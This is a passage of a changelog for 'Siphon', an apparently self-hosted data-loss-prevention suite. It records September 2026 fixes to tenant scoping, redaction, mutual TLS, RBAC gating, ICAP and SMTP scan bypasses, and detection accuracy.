  `/v1/me`, while six handlers each derived their own scope from the
  header. `tenant_scope()` is now the single resolver for scans, reads,
  exports, ring results and the feedback write. A header may agree with a
  binding and may not contradict it; a malformed selector is a 400 rather
  than a silently dropped filter.
- **fix(api): the feedback write had no tenant scope at all.** A finding
  id was enough to rule on another tenant's finding, and ids are returned
  by every read endpoint. A row outside the caller's scope now reports not
  found, which is what it is from where they stand.
- **fix(api): a feedback note ending in a multi-byte character panicked
  the request task.** The 2,000-byte truncation sliced without checking a
  character boundary.
- **fix(api): a set-but-unusable audit signing key refuses to start.**
  `SIPHON_AUDIT_SIGNING_KEY_HEX` had two failure modes handled two ways in
  the same match: a key under 32 bytes was fatal, on the reasoning that a
  misconfigured chain is worse than no chain, while a key that was not hex
  at all warned and disabled signing. So a typo left a deployment writing
  an unsigned audit log under the claim that it was tamper-evident, and
  nothing downstream could tell. Both now refuse. Unset remains supported
  and startup says the log is unsigned; **set-to-empty is now read as
  unset** rather than as a too-short key, since emptying a variable is how
  orchestrators say "off".

### siphon-fs 1.4.1

- **fix(fs): `GET /v1/findings` served every matched value in the clear.**
  The endpoint returned the ring record directly, and the ring holds the
  raw match on purpose — so every value extracted from every uploaded file
  was readable by any holder of the shared bearer key. Values now leave
  redacted, with no `unmask` parameter: this service authenticates one key
  and derives no role from it, so no caller here can be *authorised* to see
  one, and there would be no identity to record if they were. `Public`
  categories stay legible.
- **`SIPHON_ADMIN_KEY` falling back to `SIPHON_API_KEY` now warns at
  startup.** When it does, `RequireAdminAction` is not a second gate —
  anything that may upload a file may also reload overrides.

### siphon-fs 1.5.0

- **feat(fs): one credential across text and file.** siphon-fs resolves a
  bearer token exactly as siphon-api does — bootstrap `SIPHON_API_KEY`
  first, so an issued key can never shadow it, then the shared `api_keys`
  table through `siphon_auth::keys::KeyStore`. A key issued by
  `POST /v1/keys` now authenticates an upload here with the role it was
  issued with; before, a file upload was authenticated by a different
  secret than a text scan of the same bytes.

- **feat(fs)!: `SIPHON_ADMIN_KEY` is removed.** It defaulted to the scan
  key, so in the common deployment the admin gate compared one secret
  against itself and anything that could upload a file could also reload
  detection config. The routes now carry permissions from the caller's own
  key: `POST /scan` needs `Scan`, `GET /v1/findings` needs `ViewAlerts`
  (was `AdminAction`, which kept responders and auditors out of the surface
  built for them), `POST /v1/overrides/reload` needs `AdminAction`.
  `SIPHON_API_KEY_ROLE` sets what the bootstrap key resolves to, with the
  same default and the same refuse-to-start-on-unknown as siphon-api.
  **Deployments setting `SIPHON_ADMIN_KEY` should drop it and set
  `SIPHON_API_KEY_ROLE` instead**; a separate admin credential is now a
  separate issued key.

- **fix(fs): tenant scope comes from the key, not the header.** This
  service read `X-Siphon-Tenant` and nothing else, so any authenticated
  caller could write and read any tenant's rows by editing one header —
  the defect fixed in siphon-api on 2026-09-09, still open here. A bound
  key is confined to its tenant; the header may agree and may not
  contradict (403).

- **fix(fs): a stored file scan names its caller.** `scans.api_key_id` and
  `findings.api_key_id` are written from the resolved key, where
  `api_key_hash` only ever recorded the server's own key.

- Unchanged and worth stating: findings still leave redacted with no
  `unmask`. The reason inverted — this pod now knows who is asking, but
  owns no audit sink, and authorisation without accounting is the half
  that must not ship alone.

### siphon-icap 0.3.0

- **feat(icap): `SIPHON_ICAP_ON_UNSCANNABLE`.** Content this sensor saw
  and could not read — a body over `MAX_BODY_BYTES`, or a binary one — was
  allowed through with a bare 204, which on the wire is the same answer as
  "we read it and it was clean". Sending data in one oversized body was
  therefore a complete bypass of a hop believed to be enforcing. The
  default stays `pass`, because flipping it would start refusing large
  transfers on upgrade, but a pass-through now carries
  `X-DLP-Action: unscanned` with a reason and startup warns; `block`
  returns a 403 that says it could not inspect rather than claiming a
  finding.
- **fix(icap): an unknown `SIPHON_ICAP_ACTION` refuses to start.** It fell
  through to `flag`, so `SIPHON_ICAP_ACTION=blok` quietly started an
  advisory sensor in a deployment that had asked for an enforcing one.
- **fix(icap): an empty body is no longer counted against coverage.**
  There is nothing to read in one, so the figure fell as ordinary bodyless
  traffic rose.

### siphon-smtp 0.2.1

- **fix(smtp): a finding in one part must not deliver an unread one.**
  Ranking `flagged` above `indeterminate` meant a message with a detected
  value in the body and an unopenable attachment was delivered on the
  strength of the part that *was* read. Completeness is now tracked apart
  from severity: `SIPHON_SMTP_ON_INDETERMINATE` applies whenever any part
  went unread, whatever else was found. Structural parse warnings set
  incompleteness rather than only bumping the verdict, which was invisible
  to the policy as soon as anything was found.

### siphon-launcher 2.1.2

- **fix(launcher): five more keys the start API must not forward.** The env
  filter is a denylist inside a `SIPHON_` prefix allowlist, so every
  security-relevant variable added anywhere in the workspace is forwardable
  until someone remembers to name it. `SIPHON_TRUSTED_PROXIES` (the single
  check between a `Remote-Groups` header and Admin),
  `SIPHON_AUDIT_SIGNING_KEY_HEX` (hand it over and the spawner can write
  audit entries that verify), `SIPHON_ALLOW_PERMISSIVE_CORS`,
  `SIPHON_DATABASE_TLS` and the two `SIPHON_ICAP_*` action knobs were all
  missing. The filter moved to a tested `env_key_permitted`, since a list
  that rots silently is the actual problem; inverting it to name what *is*
  safe is the right shape and is left as a deliberate change, because it
  will refuse env that local workflows pass today.

### siphon-mail 0.1.1

- **`inspection()`** answers whether every part of a message was read,
  separately from what was found in the parts that were.

### chart 3.0.0

- **BREAKING: the nginx Service listens on 443, not 80.** An Ingress or
  port-forward pointing at port 80 stops working; point it at 443. The
  containerPort, NetworkPolicy ingress rule and both probes moved with it,
  the probes gaining `scheme: HTTPS`. `nginx.service.tlsPort` is gone —
  there is one port now and it is TLS. The k8s lab manifests under
  `deploy/k8s/lab/` are unaffected; they run stock nginx with their own
  ConfigMap.

### Deploy

- **fix(deploy): nginx accepts TLS only — there is no port 80.** Not a
  redirect: a redirect still accepts the TCP connection and reads a request
  line, and this ingress carries session cookies and matched sensitive
  values. Every other hop in the stack was already authenticated transport
  — nginx presents a client certificate upstream to siphon-api and
  siphon-fs, the Postgres hop is mTLS — while the last hop *into* nginx was
  plaintext. The 443 block had sat commented out since it was written
  because there was no server certificate to put in it; `mkcerts.sh` now
  mints `nginx/tls.{crt,key}` (serverAuth, SAN covering `nginx` and
  `localhost`) alongside the existing client pair. HSTS is set now that it
  means something. Compose publishes `8443:443`, and the container's own
  healthcheck verifies the chain rather than passing `-k`.
  `scripts/validate-nginx.sh` gained an assertion that plaintext on :80 is
  refused, checked by re-adding a `listen 80` and watching it fail.


- **fix(deploy): nginx served the old wireframe at `/ir/`, hiding the IR
  console behind it.** `location /ir/` aliased the baked-in
  `siphon-ir.html`, and a prefix location beats `location /` — so `/ir/`
  returned the prototype instead of the console's IR shell, and `/ir/alerts`
  (the alert queue) looked for a file at `/srv/ir/alerts` and 404'd, with no
  SPA fallback in that block to catch it. Every IR deep link was dead in a
  deployed image while the routes existed, built and passed their own tests
  — the same shape as the rest of this block: green where it was measured,
  broken where it was used. The wireframe moves to `/ir-legacy/`, which
  keeps it reachable for the surfaces the console has not absorbed yet
  without holding a path the router needs.
  `scripts/validate-nginx.sh` asked this question of `/detections` and never
  of `/ir`; it now asks it of both, and fails against the old config.

### Tooling

- **`scripts/bump-version.sh` knows the whole workspace.** It had no
  `icap`, `smtp`, `mail` or `auth` target, so four crates could not be
  bumped through the lockstep at all; `cargo check -p siphon` failed on the
  `cli` target because the root *package* is `siphon-cli`, killing the
  script after it had already written every file; and the `cli` target
  never touched `console/package.json` or the chart's `appVersion`, both of
  which track the root crate, so it left the tree failing
  `check-version-sync.sh` — the one thing it exists to prevent.

### Docs

- The route table marked the four finding reads `(admin)`; all four carry
  `RequireViewAlerts`, and a later section of `CLAUDE.md` already said so.
  The paragraph justifying the admin set claimed the evadex reads return
  unredacted matched values; they select technique names and counts.

---

## 2026-09-08

### siphon-auth 0.1.0

- **New library crate: service identity.** One Postgres connector
  (`db::DbTls` — `disable` / `require` / `mtls`) and one listener builder
  (`server::ServerTls` — a service certificate plus an optional client CA
  every peer must chain to). Replaces three byte-identical copies of the
  TLS builder in siphon-api, siphon-fs and siphon-smtp, each of which ended
  in `.with_no_client_auth()`. `tests/mtls.rs` performs real handshakes
  against certificates from `scripts/dev/mkcerts.sh`: a peer with no
  certificate, or one from another CA, never reaches the application.
- **`keys::KeyStore`** — per-caller API keys: token format, SHA-256 at
  rest, an in-memory cache that keeps serving through a Postgres outage,
  and issue / revoke / rotate with the `0013_api_keys` migration.
- **`telemetry`** — the heartbeat wire shape, lock-free `SensorCounters`,
  and (behind `telemetry-client`) a reporter that posts to siphon-api over
  mutual TLS with a Sensor-role key. `ServerTls::not_after()` reads the
  leaf certificate's validity so a heartbeat can say when it expires.

### siphon-icap 0.2.0

- **feat(icap): reports in.** `SIPHON_TELEMETRY_*` sends a heartbeat —
  scans, findings, errors, bytes, timing — to siphon-api on an interval,
  presenting its own client certificate. The ICAP side is unchanged; the
  protocol carries no TLS, and the heartbeat's transport section says so.

### siphon-api 2.12.0

- **feat(api): sensor telemetry.** `POST /v1/sensors/heartbeat` (Sensor
  role) stores what each detector reports; `GET /v1/sensors` answers, per
  detector and per instance, whether it is up (liveness from heartbeat
  age), how available it has been (slots received ÷ expected over 24 h and
  7 d — no figure, never a fake 0 %, when nothing was expected yet), whether
  each hop is mutual TLS (listener, database, certificate days left; a hop
  the sensor lacks is n/a), and what it caught (counter deltas per restart
  segment, analyst precision from verdicts). siphon-api writes its own row.
  Sensors expected but never heard from are listed as such, not omitted.

- **feat(api): mutual TLS on both hops.** `SIPHON_TLS_CLIENT_CA` makes the
  listener require a client certificate from the deployment CA — nginx
  holds one; nothing else in the cluster does — and startup now warns when
  TLS is on without it, because encrypted is not authenticated.
  `SIPHON_DATABASE_TLS=mtls` presents `SIPHON_DATABASE_CLIENT_CERT`/`_KEY`
  to Postgres and refuses to start without them; `require` presents them if
  set. Half-configured TLS (a certificate without a key, a client CA on a
  plaintext bind) is a startup error rather than a silent downgrade.
- **feat(api): per-caller API keys.** `POST /v1/keys` issues a key with a
  role, an optional tenant, an owner and an expiry (default a year); the
  secret appears in that one response and nowhere else. `GET`, `DELETE`
  (soft, idempotent) and `POST …/rotate` (new secret, same id, old one valid
  for a grace window) complete the lifecycle, each with a `KEY_*` audit
  event naming the key and never the secret. `auth_middleware` resolves the
  bootstrap `SIPHON_API_KEY` first, then the store — one SHA-256 and one
  map read against a cache refreshed every `SIPHON_API_KEY_REFRESH_SECS`.
  `scans.api_key_id` and `findings.api_key_id` attribute every scan to its
  key; `GET /v1/me` reports `key_id` and `tenant`. New `Sensor` role and
  `ReportTelemetry` permission for detectors reporting in. `GET /v1/roles`
  is rendered from the model — it had listed four roles by hand since the
  fifth landed.
- **fix(api): the scan routes are gated.** `POST /scan` and `/scan/stream`
  need `Scan`, `/scan/batch` needs `BatchScan`. `Permission::Scan` was
  declared, tabulated in the RBAC matrix and bound to nothing, so
  `Auditor` — the role whose definition is that it reads and never acts —
  could submit scans. `Responder` scans but does not batch, pinned by test.
- **feat(api): four IR roles, and alerts stop being admin-only.** New
  `ResponderReadOnly` (sees and unmasks, cannot act) and `Auditor` (reads
  everything masked, always — no unmask permission exists for it to hold).
  New `ViewAlerts` / `ReviewAlerts` permissions; the alert read endpoints
  moved from `AdminAction` to `ViewAlerts`, which had only been keeping
  responders and auditors out of the surface built for them once masking
  went server-side. `POST /v1/findings/{id}/feedback` needs `ReviewAlerts`;
  `prune` stays `AdminAction`.
- C2's `/findings` route is `/detections`; IR's queue is `/ir/alerts`. A
  detection is anything recorded; an alert is the subset that wants a human.
  The API and schema still say `findings`.
- Design for per-caller API keys, tenant binding and the service surface:
  `docs/architecture/api-keys.md`.

### siphon-fs 1.4.0

- **feat(fs): a TLS listener, and a mutual one.** siphon-fs served plaintext
  and relied on the mesh while taking file uploads full of the data the
  scanner detects. `SIPHON_FS_TLS_CERT` / `_KEY` / `_CLIENT_CA` mirror
  siphon-api's under their own prefix (siphon-launcher runs both from one
  environment). Plaintext still works and now warns on a non-loopback bind.
- Postgres connector via siphon-auth: `SIPHON_DATABASE_TLS=mtls` and the
  client-certificate variables, identical to siphon-api.
- Reports in (`SIPHON_TELEMETRY_*`): listener TLS state and certificate
  expiry, database mode, and upload counts, to siphon-api over mTLS.

### siphon-smtp 0.2.0

- Reports in (`SIPHON_TELEMETRY_*`): database mode and message counts.
  An indeterminate verdict — the milter did not finish looking — counts as
  an error, not a clean scan.

- **feat(smtp): the milter's own client certificate to Postgres**, through
  siphon-auth. Mail rows carry whole messages; the writer that stores them
  now proves who it is. The MTA-facing side is unchanged — the milter
  protocol carries no TLS, so that stays `SIPHON_SMTP_ALLOWED_NETS`.

### chart 2.5.0

- **`tls.internal`, on by default.** One Secret per identity (api, fs,
  postgres, nginx client, database client — CN = `postgres.username`),
  issued by cert-manager from a chart-bootstrapped CA or an Issuer you name
  (`tls.internal.certManager`), or mounted from your PKI. siphon-api and
  siphon-fs get their listener and database identities; nginx its client
  certificate; the bundled Postgres serves TLS and mounts
  `files/pg_hba.conf` — `hostssl … scram-sha-256 clientcert=verify-full`
  and nothing else. siphon-fs's probes become `tcpSocket` while it is on,
  since kubelet cannot present a client certificate.
- The shipped nginx image proxies to `https://` upstreams with
  `proxy_ssl_verify on` and presents its client certificate.
  `scripts/validate-nginx.sh` proves both: an upstream from a stranger's CA
  gets a 502, and siphon-api sees `CN=siphon-nginx`.
- docker-compose gains `postgres` (TLS + client certs, same `pg_hba.conf`)
  and `certs-init`, which stages `deploy/certs/` from
  `scripts/dev/mkcerts.sh` into per-service volumes with the right
  ownership. The siphon-api and siphon-fs images now carry `curl`, which
  their healthchecks have invoked since they were written without it ever
  being installed.

### siphon-api 2.11.0

- **feat(api): proxy identity binds to an RBAC role.** `Remote-User` /
  `Remote-Groups` from the authenticating proxy now decide the caller's role,
  believed only when the TCP peer is in `SIPHON_TRUSTED_PROXIES`. nginx's
  `/api/` gained an `auth_request` that accepts either a bearer key or an
  Authelia session, so Authelia's per-group rules run for the first time.
  Previously a valid bearer key resolved unconditionally to `Admin`, and the
  proxy's rules for `^/api/...` never executed — the role model bound to
  nothing.
  - New `SIPHON_API_KEY_ROLE` (default `admin`, warns when unset) sets what a
    bare bearer key resolves to. Existing automation is unaffected.
  - New roles: `Responder` (incident response). New permissions: `UnmaskPii`,
    `UnmaskPci`.
  - An authenticated user whose groups map to nothing gets `Viewer`.
  - **Action required:** set `SIPHON_TRUSTED_PROXIES` to your reverse proxy.
    Without it no forwarded identity is trusted and every human caller falls
    back to the bearer-key role.

- **feat(api): matched values are redacted server-side.** `/v1/findings`,
  `/v1/findings/pg` and `/v1/findings/export` now return `219•••••999` by
  default for every caller. Values in the clear require `?unmask=pii,pci`
  *and* the matching permission; each disclosure emits an `UNMASK` audit
  event and a structured log line carrying actor, role, endpoint and count —
  never the values. Category classification fails closed, so an unclassified
  category is treated as PII.
  - **Breaking for API consumers that read `matched_text`:** add
    `?unmask=pii` (and hold `UnmaskPii`) to keep receiving values.

- **feat(api): `GET /v1/me`** — caller identity, role, auth source and
  permission list, so a client can render only affordances that will work.
---

## 2026-09-08 — phone span correctness

### siphon-core 2.9.1

- **fix(core): `US Phone Number` no longer reports its leading separator.**
  The pattern asserts "not glued to a preceding digit" by *consuming* a
  non-digit, because the `regex` crate has no lookbehind. That character
  landed inside the reported span and inside `Match::text`, so
  `Phone: 613-859-6932` came back as `": 613-859-6932"`. Both
  `redacted_text()` and `masked_text()` work off that text, so redaction
  covered one or two characters that were never part of the value, and a
  consumer masking by span over-masked identically.

  Measured on 3,000 samples of the Canadian public-contact corpus, this
  affected **2,310 of 2,310** phone findings. Exact-span agreement with the
  corpus annotations goes 0% → 96.3%; the residual 3.7% is entirely the
  corpus annotating an extension (`450-478-5960 ext. 8152`) as part of the
  number, which Siphon deliberately does not.

- **fix(core): a pattern may report a capture group instead of its whole
  match.** When a regex declares capture group 1, that group is the reported
  span; the full match still does the asserting. This is how the phone guard
  keeps working without leaking into the span. No other pattern carries a
  capturing group, so the remaining 571 stay on the cheaper `find_iter`
  path — the choice is made per regex off `captures_len`, so a runtime regex
  override is honoured too.

- **fix(core): `E.164 Phone Number` specificity 0.40 → 0.35.** The
  country-specific phone patterns are meant to win dedup ties against the
  generic E.164 shape, and did — but only because the over-wide phone span
  made them longer, which is dedup's *last* tiebreaker. With the spans now
  identical every tiebreaker tied and the generic label won. The ordering is
  stated in the specificity table rather than resting on a bug. No verdict
  changes at the default `min_confidence` of 0.6: an E.164-only finding was
  already below it at 0.40.

  Known residual: `US NPI` (`\b[12]\d{9}\b`, Luhn-checked) also ties
  `US Phone Number` at 0.40 and can now win on a 10-digit NANP number that
  happens to pass the NPI check digit — 2 of 2,310 in the corpus sample.
  Pre-existing whenever the phone sat at the start of a line; the span fix
  makes it reachable mid-line. Deliberately not addressed here, as narrowing
  NPI is a detection-policy change that wants its own measurement.

---

## 2026-09-07 — locale-signal survey

### siphon-core 2.9.0

- **feat(core): `FileMetadata.language` — BCP-47 document language.**
  Promoted from the raw bag where it was filed under the incorrect `cp:language`
  key. Source: `dc:language` in OOXML `docProps/core.xml` and PDF XMP.
  Survey-only: not yet used to gate or weight detection.

- **feat(core): `FileMetadata.locale` — primary editing locale.**
  Parsed from `w:themeFontLang/@w:val` in OOXML `word/settings.xml` (e.g.
  `"en-US"`, `"fr-CA"`). This is the language the author's Word install was
  configured for — a strong attribution signal independent of the document
  content. Survey-only: not yet used to gate or weight detection.

- **fix(core): `dc:language` raw prefix corrected.** Unknown `core.xml` tags
  were filed under `cp:*` (the custom-properties namespace) but that file
  contains Dublin Core properties — they are now filed as `dc:*`.

---
---

## 2026-09-07 — ICAP/SMTP protocol security (round 5)

### siphon-icap 0.1.4

- **fix(icap): oversized-body audit path was dead code / partial-scan bypass.**
  `read_chunked_buf` accumulated chunks up to `max_body_bytes` and silently
  drained any remainder, meaning `req.body.len()` could never exceed the cap
  and the `pass-oversized` warn + audit event in `handle_scan` was unreachable.
  A sender who placed clean content in the first 10 MB and sensitive data after
  would have their body partially scanned with no `pass-oversized` record and
  no indication that later content was unseen. Fixed: `read_chunked_buf` now
  returns a `(Vec<u8>, bool)` pair; the bool (`truncated`) is `true` when any
  chunk was drained without storing. `handle_scan` checks `req.body_truncated`
  directly, makes the audit event reachable, and accurately reports the stored
  byte count in the warning log.

### siphon-smtp 0.1.3

- **fix(smtp): envelope address not sanitized for embedded newlines.**
  `envelope_address()` stripped angle brackets but did not remove `\r`, `\n`,
  or `\0`. A compromised or malicious MTA could pass a MAIL FROM or RCPT TO
  containing embedded newlines, which `raw_message()` would write verbatim into
  reconstructed RFC 5322 headers, corrupting Postgres storage. Fixed by
  filtering those three characters before storing the address. Exploitability
  requires a trusted-peer MTA to be compromised, so LOW severity.

## 2026-09-07 — per-category baselines

### siphon-api 2.10.0

- **feat(api): `POST /v1/baselines/snapshot` — compute and store a baseline.**
  Queries `evadex_findings` for per-category recall (detected / planted) and
  `findings.analyst_verdict` for per-category precision (tp / (tp+fp)), merges
  by category, computes F1 and Wilson 95% confidence intervals, and persists
  everything under a new `baseline_snapshots` row. The label field lets teams
  name a snapshot ("pre-refactor", "after-zip-fix"). Admin-only.

- **feat(api): `GET /v1/baselines` — list snapshots.** Returns all snapshots
  newest-first with id, created_at, label, scanner_version, and category_count.

- **feat(api): `GET /v1/baselines/current` — most recent snapshot.**
  Full per-category breakdown including recall_val, precision_val, f1_val,
  and both Wilson 95% CI bounds for each metric. Fields are absent (not null)
  when a source has no data for a category.

- **feat(api): `GET /v1/baselines/{id}` — any snapshot by id.** Same shape
  as /current but addressed by UUID.

- **feat(api): `GET /v1/baselines/delta?from=&to=` — compare two snapshots.**
  Returns a per-category row with `recall_delta`, `precision_delta`, and
  `f1_delta` (to − from), sorted by abs(recall_delta) descending so the
  biggest regressions surface first. This is the "Card Expiry recall -4%"
  display FUTURE.md asks for rather than a binary red/green.

- **feat(api): migration 0012 — `baseline_snapshots` + `category_baselines`.**
  `baseline_snapshots` groups a computation event; `category_baselines` holds
  one row per (snapshot, category) with point estimates and confidence
  intervals. A partial index on (snapshot_id, category) keeps the delta join
  efficient. Deleting a snapshot cascades to its category rows.

Bumps siphon-api 2.9.0 → 2.10.0; all four lockstep files updated.
Version-sync script: 24/24 ✓.
changed in a given wave.

## 2026-09-07 — obfuscate generator extensions

### siphon 2.4.0

- **fix(cli): Canada SIN obfuscation now produces Luhn-valid output.** Previously
  `obfuscate_ssn` replaced digits randomly; the replacement was not Luhn-valid
  and would have failed the validator. `generate_luhn_sin` generates a proper
  9-digit Luhn-valid SIN with a valid first digit (1-7 or 9).

- **fix(cli): IBAN obfuscation now produces mod-97-valid output.** The previous
  generator randomized the check digits without recomputing them; the result
  would fail `is_valid_iban`. The new `generate_valid_iban` preserves the
  original country code and length, generates a random BBAN, and computes the
  correct 2-digit check per ISO 13616.

- **feat(cli): Australia TFN generator.** Generates a weighted-mod-11-valid
  9-digit TFN. Output passes `is_valid_australia_tfn`.

- **feat(cli): Australia Medicare generator.** Generates a weighted-mod-10-valid
  10-digit Medicare number (first digit 2-6). Output passes
  `is_valid_australia_medicare`.

- **feat(cli): ICCID generator.** Generates a 19-digit Luhn-valid ICCID starting
  with `89` (telecom major industry identifier). Output passes `is_valid_iccid`.

- **feat(cli): DEA number generator.** Generates a structurally valid DEA number
  with correct weighted-sum check digit and a valid first-letter registrant code.
  Output passes `is_valid_dea_number`.

- **feat(cli): India PAN generator.** Generates a structurally valid 10-character
  PAN (`AAAPNNNNA` shape) with the 4th character constrained to a valid entity
  type code (P/C/H/A/B/G/J/L/F/T). Passes `is_valid_india_pan`.

- **feat(cli): South Africa ID generator.** Generates a 13-digit Luhn-valid SA ID
  with an embedded plausible DOB (YYMMDD 01-28 day range), random sequence
  digits, and citizenship code 0 or 1. Output passes `is_valid_south_africa_id`.

---

Format follows [Keep a Changelog](https://keepachangelog.com/), adapted for
the per-crate SemVer model documented in `CLAUDE.md`. Older
workspace-single-version history (every crate moving in lockstep) lives in
`docs/CHANGELOG.md` and ends at the workspace `2.1.0` release on
2026-04-07. After that point, each crate publishes its own version stream,
starting from this file.

---

## 2026-09-07 — analyst feedback

### siphon-api 2.10.0

- **feat(api): analyst verdict endpoint `POST /v1/findings/{id}/feedback`.**
  Analysts can now mark any persisted finding as a true positive (`tp`), false
  positive (`fp`), or `unsure`. Each verdict records a timestamp and a SHA-256
  hash of the submitting key so the history is attributable. An optional
  free-text `note` (≤ 2 000 chars) can accompany the verdict.

  The endpoint is admin-only — it touches rows that carry unredacted matched
  values, so it inherits the same access gate as `GET /v1/findings/pg`.
  Idempotent: a second POST overwrites the first, supporting corrections
  without a DELETE step.

- **feat(api): feedback fields on `GET /v1/findings/pg` response.** The
  `analyst_verdict`, `reviewed_at`, and `review_note` columns are now included
  in paginated findings results. Fields are omitted (not null) when a finding
  has not been reviewed, keeping the existing response shape backward-compatible.

- **feat(api): migration 0011 — `analyst_verdict` columns on `findings`.**
  `ALTER TABLE findings ADD COLUMN analyst_verdict TEXT CHECK(…)` plus
  `reviewed_by_hash BYTEA`, `reviewed_at TIMESTAMPTZ`, `review_note TEXT`, and
  a partial GIN index on `(analyst_verdict, category) WHERE analyst_verdict IS
  NOT NULL`. This is the prerequisite for the per-category precision/recall
  metrics, the self-updating specificity table, and the lightweight reranker
  described in FUTURE.md — all three need at least one labelled verdict before
  they have anything to compute against.

---

## 2026-09-07 — performance corpus tooling

### Documentation

- **docs: performance corpus scripts and benchmark harness** (`FUTURE.md`
  item 3). `scripts/corpus/fetch.sh` downloads ~25 public-domain documents
  from Project Gutenberg, govinfo.gov, and federalregister.gov across small
  (30–200 KB), medium (200–600 KB), and large (600 KB–1 MB) size tiers.
  `scripts/corpus/screen.sh` enforces the data provenance policy by running
  the scanner against every file and exiting non-zero if any finding above 0.7
  confidence is returned — no real sensitive data may enter the corpus.
  `scripts/corpus/bench.sh` scans each file individually, measures wall-clock
  time per file, prints a throughput table, and appends a timestamped record to
  `corpus/bench.log` for trend tracking. `docs/BENCHMARKS.md` documents the
  full process, contrasts the corpus benchmark with the synthetic benchmark
  (`src/bin/benchmark.rs`), explains what real documents reveal that synthetics
  cannot, and records the last-measured numbers (currently a placeholder — run
  `bench.sh` to populate). Raw documents live in `corpus/raw/`, which is
  gitignored.

---

## 2026-09-07 — detection correctness wave

### siphon-core 2.8.1

- **fix(core): separator-dependent patterns now match.** 53 patterns whose
  regexes mandate a literal separator (US ZIP+4 Code, Japan Postal Code,
  Brazil CEP, NDC Code, date patterns) could never fire: normalization strips
  those separators before the pattern runs, and "205000003" is all the scanner
  ever saw. Fix: patterns that find nothing on normalized text and require a
  separator are re-run over the pre-normalization text. Only fires when
  normalization actually changed the text; overhead is +7.8% on a document
  that triggers normalization.

- **fix(core): PDFs were never parsed; wire pdf-extract and signal unfaithful
  reads.** `pdf-extract` was compiled into every build and never called. The
  magic-byte sniffer matched `%PDF` and fell through to the plain-text reader.
  Real-world PDF content streams are FlateDecode-compressed, so the bytes read
  as text find nothing. Measured on a two-line PDF carrying an SSN and a card
  number: both missed. After wiring pdf-extract both are found. Extraction now
  signals unfaithful reads (`format: "unparsed"`, `warnings` non-empty) so
  callers can distinguish "nothing in this document" from "nothing in the bytes
  we could read" — the milter uses this to defer rather than return clean.

### siphon-cli 2.3.1

- **fix(cli): XML text nodes were concatenated with no separator.** The
  separator logic in `strip_xml_tags` was a comment above an empty `if` block.
  Every XML-based format (DOCX, XLSX, PPTX, OpenDocument, MHTML) glued
  adjacent text nodes together, causing both missed detections (header + SSN →
  "SSN219-09-9999", no match) and fabricated ones (two unrelated 8-digit
  columns → one Luhn-valid card). Fix uses `XML_BREAK_TAGS` to emit newlines
  at document boundaries only — not at run-level `<w:r>` elements where Word
  splits a word across runs.

- **fix(cli): let the bytes decide the format, not the filename.**
  Extension-based dispatch was a complete bypass: a zip renamed to `.txt` went
  to the plain-text reader and returned a faithful clean result. Bytes now lead;
  extension corroborates within a confirmed family. Disagreements are recorded
  in `metadata["format_mismatch"]`. Policy controlled by
  `SIPHON_ON_FORMAT_MISMATCH` (`flag` / `reject` / `ignore`; default `flag`).

- **fix(cli): an image with no barcode is inspected, not unreadable.** rxing
  reports an image with no barcode as `Err(NotFoundException)`, not as an
  empty result. The extractor used `?`, collapsing that outcome into the error
  path — every photo in a mail message caused a tempfail under the fail-closed
  milter policy.

- **refactor(cli): replace prometheus crate with in-house registry.** The
  prometheus crate brought procfs and protobuf machinery for four counters and
  a histogram. Replaced with ~530 lines over atomics producing the same text
  exposition format. 9–18 fewer transitive deps per artifact; `/v1/metrics`
  output is unchanged.

### siphon-smtp 0.1.1

- **fix: unfaithful extraction now defers the message.** The milter was
  discarding the `faithful` signal from `extract_text` and treating any
  `Ok` result as fully inspected. A PDF the parser could not read came back
  as `Ok` with bytes-as-text and a clean scan — "nothing in the bytes we
  could read", not "nothing in this document". The milter now routes
  unfaithful parts to `PartStatus::Error` so the message reconciles to
  `indeterminate` and defers under the fail-closed default.

- **fix: an image with no barcode no longer defers the message.** rxing's
  `NotFoundException` was collapsed into the error path, so every photo caused
  a tempfail. A successfully decoded image with no encoded text is now
  `scanned-clean`, not uninspected.

---

## 2026-09-05 — siphon-smtp: SMTP DLP

### siphon-smtp 0.1.0 (new crate)

- **feat(milter): Sendmail/Postfix mail filter.** Step 4 of the email-dlp
  build order, and the last one. The MTA holds a message while the filter
  decides, then the verdict is stamped into the headers (§1: annotate, don't
  block).

  `protocol.rs` is the wire format, kept pure and tested directly. Every byte
  comes from the MTA relaying attacker-chosen content, and the framing is
  length-prefixed — the classic shape for allocate-what-they-told-you bugs.
  The declared length is checked against a 1 MB ceiling *before* anything is
  reserved; a header claiming 4 GB is refused with five bytes buffered.
  Unknown commands are carried rather than fatal, and strings decode lossily
  because mail is full of headers that are not valid UTF-8 — failing the parse
  would turn a mildly malformed message into an undeliverable one under the
  fail-closed default.

  `policy.rs` implements §4.4: `SIPHON_SMTP_ON_INDETERMINATE =
  defer|quarantine|deliver`, defaulting to `defer`. An unknown value is an
  error, never a silent fallback — a typo must not flip a deployment from
  fail-closed to fail-open. Startup refuses `quarantine` outright rather than
  behaving as `defer`, because there is nowhere to hold a message yet and
  silently substituting a different failure direction is the thing §4.4
  exists to prevent.

  Every path that did not finish looking — timeout, scan panic, oversize,
  MIME structural warning, unopenable attachment — yields `indeterminate`,
  never `clean`.

- **feat(milter): envelope, tenant and direction.** The sender and recipients
  come from `MAIL FROM` and `RCPT TO`, not from the `From:` and `To:` headers:
  headers are author-supplied and freely forged, and `To:` need not name the
  actual recipients once Bcc or list expansion is involved. Persisting the
  headers would record what the sender claimed rather than what the MTA
  accepted. `<>` — a bounce's null sender — becomes `None` rather than an
  empty string, because "no envelope sender" is a real state.

  The subject is stored as a SHA-256 hash. It is often the most sensitive text
  in a message ("Q3 layoff list"), and the investigation use is correlating
  identical subjects, which a hash serves.

  Direction is configured (`SIPHON_SMTP_DIRECTION`), not inferred: Postfix
  already knows which chain the filter is wired into, and guessing from the
  message gets relayed and forwarded traffic wrong.

- **fix(deploy): adding workspace members broke two Dockerfiles.**
  `Dockerfile.api` and `Dockerfile.icap` enumerate each member's `Cargo.toml`
  for a dependency-cache stub layer. Cargo parses the whole workspace even for
  `-p <one-crate>`, so a member whose manifest was not copied fails the build
  with "failed to load manifest for workspace member" — verified by
  reconstructing the stub layout, not assumed. Both now list the two new
  crates. `Dockerfile.smtp` copies `crates/` wholesale instead, like
  `Dockerfile.fs`, so it cannot drift the same way.

- **chore(deploy): compose service and version-sync coverage.** The milter is
  covered by `check-version-sync.sh` from its first release rather than
  retrofitted — siphon-icap shipped without coverage and its Dockerfile LABEL
  and compose tag have had nothing keeping them honest since. Not added to the
  Helm chart, matching siphon-icap: new protocol services ship in compose
  first.

